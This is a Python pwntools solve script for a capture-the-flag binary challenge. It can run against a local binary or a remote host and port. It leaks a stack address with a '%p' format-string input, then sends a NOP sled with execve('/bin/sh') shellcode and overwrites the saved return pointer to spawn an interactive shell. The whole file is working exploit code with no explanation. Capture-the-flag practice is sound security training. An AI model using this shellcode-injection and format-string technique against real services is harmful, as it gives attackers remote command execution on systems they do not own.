from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def se(_data):
    chall.send(_data)

def main():
    sla(b'> ', b'a' * 0x40)
    chall.recvuntil(b'so ' + b'a' * 0x40)
    num = int.from_bytes(chall.recv(1), 'little')
    sla(b'many honks?', str(num).encode())
    sla(b'name again?', b'||%p')
    chall.recvuntil(b'||')
    shellcode_ptr = int(chall.recv(14).decode(), 16) - 0x126
    payload = asm('''nop''') * 0x140 + asm(shellcraft.execve("/bin/sh", 0, 0))
    payload += b'\x00' * (8 - (len(payload) % 8))
    payload += p(0) * ((0x170 - len(payload)) >> 3) + p(0) + p(shellcode_ptr)
    se(payload)
    chall.interactive()

if __name__ == "__main__":
    main()
